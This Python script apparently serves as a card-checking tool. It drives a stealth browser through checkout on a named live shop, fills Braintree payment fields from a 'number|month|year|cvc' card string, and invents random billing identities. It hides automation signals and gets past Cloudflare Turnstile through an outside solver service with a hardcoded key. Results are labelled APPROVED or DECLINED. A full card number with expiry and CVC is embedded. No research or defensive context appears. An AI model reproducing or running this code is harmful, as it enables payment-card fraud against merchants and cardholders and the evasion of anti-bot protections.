import asyncio
import json
import random
import sys
import traceback
from urllib.parse import urlparse, urlencode

import requests


def log(*args):
    print(*args, flush=True)
    sys.stdout.flush()


UMBRA_URL = "https://sources-blvd-reduced-renewal.trycloudflare.com"
UMBRA_KEY = "akana123"

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.0 Safari/605.1.15",
)

FIRST_NAMES = ("Wafa", "James", "Mike", "Sarah", "Karen", "David", "Lisa", "Mark", "Emma", "Chris")
LAST_NAMES = ("Bro", "Nguyen", "Patel", "Carter", "Miller", "Davis", "Wilson", "Anderson", "Taylor", "Thomas")


def build_billing():
    return {
        "first_name": random.choice(FIRST_NAMES),
        "last_name": random.choice(LAST_NAMES),
        "address_1": "W232N2950 Roundy Cir E",
        "city": "Pewaukee",
        "state": "WI",
        "postcode": "53072",
        "country": "US",
        "phone": "(449) 853 6712",
        "email": f"test{random.randint(100,9999)}@gmail.com",
    }


class UmbraSolver:
    def __init__(self, debug=True):
        self.api_url = UMBRA_URL.rstrip("/")
        self.api_key = UMBRA_KEY
        self.debug = debug

    def log(self, msg):
        if self.debug:
            log(f"[UMBRA] {msg}")

    def solve(self, site_url, timeout=180):
        try:
            full_url = f"{self.api_url}/v1/cloudflare/turnstile"
            self.log(f"calling {full_url}")
            r = requests.get(
                full_url,
                params={"url": site_url},
                headers={"X-API-Key": self.api_key},
                timeout=timeout,
                verify=False,
            )
            self.log(f"HTTP {r.status_code}")
            if r.status_code != 200:
                self.log(f"body: {r.text[:300]}")
                return "", {}
            data = r.json()
            if not data.get("ok"):
                self.log(f"failed: {data.get('error', 'unknown')}")
                return "", {}
            result = data.get("result", {})
            if not result.get("success"):
                self.log(f"result failed: {result.get('error', 'unknown')}")
                return "", {}
            token = result.get("token", "")
            cookies = result.get("cookies", {}) or {}
            self.log(f"✅ token: {token[:60]}...")
            return token, cookies
        except Exception as e:
            self.log(f"exception: {e}")
            return "", {}


class PlaywrightCheckout:
    def __init__(self, site_url, debug=True):
        self.base_url = site_url.rstrip("/")
        self.checkout_url = f"{self.base_url}/checkout/"
        self.debug = debug
        self.umbra = UmbraSolver(debug=debug)

    def log(self, msg):
        if self.debug:
            log(f"[PW] {msg}")

    async def _smart_fill(self, page, selectors, value):
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if await loc.count() > 0:
                    await loc.fill(value)
                    return True
            except Exception:
                continue
        return False

    async def _smart_click(self, page, selectors):
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if await loc.count() > 0 and await loc.is_visible():
                    await loc.click()
                    return True
            except Exception:
                continue
        return False

    async def run(self, card_str, product_id=None):
        try:
            from patchright.async_api import async_playwright
        except ImportError:
            return {"status": "ERROR", "message": "patchright not installed"}

        parts = card_str.split("|")
        if len(parts) < 4:
            return {"status": "ERROR", "message": "Invalid card format"}

        card_num = parts[0].strip()
        card_mm = parts[1].strip()
        card_yy = parts[2].strip()
        card_cvc = parts[3].strip()
        if len(card_yy) == 2:
            card_yy = "20" + card_yy
        expiry = f"{card_mm}/{card_yy[2:]}"

        billing = build_billing()
        log(f"[RUN] billing: {json.dumps(billing)}")

        async with async_playwright() as p:
            log("[RUN] launching browser...")
            browser = await p.chromium.launch(
                headless=False,
                args=[
                    "--disable-blink-features=AutomationControlled",
                    "--no-sandbox",
                    "--disable-dev-shm-usage",
                ],
            )
            context = await browser.new_context(
                user_agent=random.choice(USER_AGENTS),
                viewport={"width": 1366, "height": 900},
                locale="en-US",
            )
            await context.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                window.chrome = {runtime: {}};
            """)
            page = await context.new_page()

            # capture console
            page.on("console", lambda msg: log(f"[BROWSER] {msg.type}: {msg.text[:200]}"))
            page.on("pageerror", lambda err: log(f"[PAGE ERROR] {err}"))

            try:
                if product_id:
                    log(f"[RUN] adding product {product_id}...")
                    await page.goto(
                        f"{self.base_url}/?add-to-cart={product_id}",
                        wait_until="domcontentloaded",
                        timeout=30000,
                    )
                    await page.wait_for_timeout(2000)

                log(f"[RUN] going to {self.checkout_url}")
                await page.goto(self.checkout_url, wait_until="domcontentloaded", timeout=60000)
                await page.wait_for_timeout(3000)
                log(f"[RUN] landed on: {page.url}")
                log(f"[RUN] title: {await page.title()}")

                # check for cloudflare
                content = await page.content()
                if "Just a moment" in content or "cf-chl" in page.url:
                    log("[RUN] !! Cloudflare challenge !!")

                log("[RUN] filling shipping...")
                await self._smart_fill(page, ['#shipping_first_name', '[name="shipping_first_name"]'], billing["first_name"])
                await self._smart_fill(page, ['#shipping_last_name', '[name="shipping_last_name"]'], billing["last_name"])
                await self._smart_fill(page, ['#shipping_address_1', '[name="shipping_address_1"]'], billing["address_1"])
                await self._smart_fill(page, ['#shipping_city', '[name="shipping_city"]'], billing["city"])
                await self._smart_fill(page, ['#shipping_postcode', '[name="shipping_postcode"]'], billing["postcode"])
                await self._smart_fill(page, ['#shipping_phone', '[name="shipping_phone"]'], billing["phone"])
                await self._smart_fill(page, ['#billing_email', '[name="billing_email"]'], billing["email"])
                try:
                    await page.select_option('#shipping_country, [name="shipping_country"]', 'US')
                    await page.select_option('#shipping_state, [name="shipping_state"]', 'WI')
                except Exception:
                    pass

                # click continue to shipping
                log("[RUN] click continue to shipping")
                await self._smart_click(page, [
                    '#continue-to-shipping-btn',
                    'button:has-text("Continue to Shipping")',
                    'button[name="continue"]',
                ])
                await page.wait_for_timeout(3000)

                # select shipping method
                log("[RUN] select shipping method")
                try:
                    radio = page.locator('input[name="shipping_method[0]"]').first
                    if await radio.count() > 0:
                        await radio.check()
                except Exception:
                    pass

                # click continue to payment
                log("[RUN] click continue to payment")
                await self._smart_click(page, [
                    '#continue-to-payment-btn',
                    'button:has-text("Continue to Payment")',
                ])
                await page.wait_for_timeout(3000)

                # select braintree_cc
                log("[RUN] select braintree_cc")
                try:
                    await page.check('#payment_method_braintree_cc')
                except Exception:
                    pass
                await page.wait_for_timeout(2000)

                # fill card in iframes
                log("[RUN] fill card fields")
                try:
                    number_frame = page.frame_locator('iframe[name="braintree-hosted-field-number"]')
                    await number_frame.locator('input').first.fill(card_num)
                    log("[RUN] card number filled")

                    exp_frame = page.frame_locator('iframe[name="braintree-hosted-field-expirationDate"]')
                    await exp_frame.locator('input').first.fill(expiry)
                    log("[RUN] expiry filled")

                    cvv_frame = page.frame_locator('iframe[name="braintree-hosted-field-cvv"]')
                    await cvv_frame.locator('input').first.fill(card_cvc)
                    log("[RUN] cvv filled")
                except Exception as e:
                    log(f"[RUN] card fill error: {e}")
                    traceback.print_exc()

                await page.wait_for_timeout(2000)

                # solve turnstile via umbra
                log("[RUN] solving turnstile...")
                turnstile_token, cookies = self.umbra.solve(self.checkout_url)

                if turnstile_token:
                    log("[RUN] injecting turnstile token")
                    injected = await page.evaluate(
                        """(token) => {
                            const el = document.querySelector('input[name="cf-turnstile-response"]');
                            if (el) { el.value = token; el.dispatchEvent(new Event('input', {bubbles: true})); }
                            return !!el;
                        }""",
                        turnstile_token,
                    )
                    log(f"[RUN] turnstile set: {injected}")

                    if cookies:
                        cookie_list = []
                        domain = urlparse(self.base_url).netloc
                        for k, v in cookies.items():
                            cookie_list.append({"name": k, "value": v, "domain": domain, "path": "/"})
                        try:
                            await context.add_cookies(cookie_list)
                            log(f"[RUN] added {len(cookie_list)} cookies")
                        except Exception as e:
                            log(f"[RUN] cookie error: {e}")

                # continue to order review
                log("[RUN] click continue to order review")
                await self._smart_click(page, [
                    'button:has-text("Continue to Order Review")',
                    '#continue-to-order-review-btn',
                ])
                await page.wait_for_timeout(3000)

                # place order
                log("[RUN] click place order")
                await self._smart_click(page, [
                    '#place_order',
                    'button:has-text("Place Order")',
                    'button[type="submit"].alt',
                ])
                await page.wait_for_timeout(15000)

                # read result
                page_text = await page.inner_text('body')
                page_url = page.url
                log(f"[RUN] final url: {page_url}")
                log(f"[RUN] page text: {page_text[:400]}")

                lower = page_text.lower()
                if ('thank you' in lower or 'order received' in lower
                        or 'order-received' in page_url or 'order confirmation' in lower):
                    return {"status": "APPROVED", "url": page_url, "message": "Order placed"}

                try:
                    err = page.locator('.woocommerce-error').first
                    if await err.count() > 0:
                        msg = await err.inner_text()
                        return {"status": "DECLINED", "url": page_url, "message": msg[:300]}
                except Exception:
                    pass

                return {"status": "DECLINED", "url": page_url, "message": page_text[:300]}

            except Exception as e:
                log(f"[RUN] EXCEPTION: {e}")
                traceback.print_exc()
                return {"status": "ERROR", "message": str(e)[:300]}
            finally:
                await browser.close()


async def main():
    SITE = "https://medicalmonks.com"
    CARD = "4269380085791246|05|2028|864"

    log("=" * 60)
    log(f"Testing on: {SITE}")
    log(f"Card: {CARD}")
    log("=" * 60)

    checkout = PlaywrightCheckout(SITE, debug=True)
    result = await checkout.run(CARD)

    log("=" * 60)
    log("RESULT:")
    log(json.dumps(result, indent=2, ensure_ascii=False))
    log("=" * 60)


if __name__ == "__main__":
    asyncio.run(main())
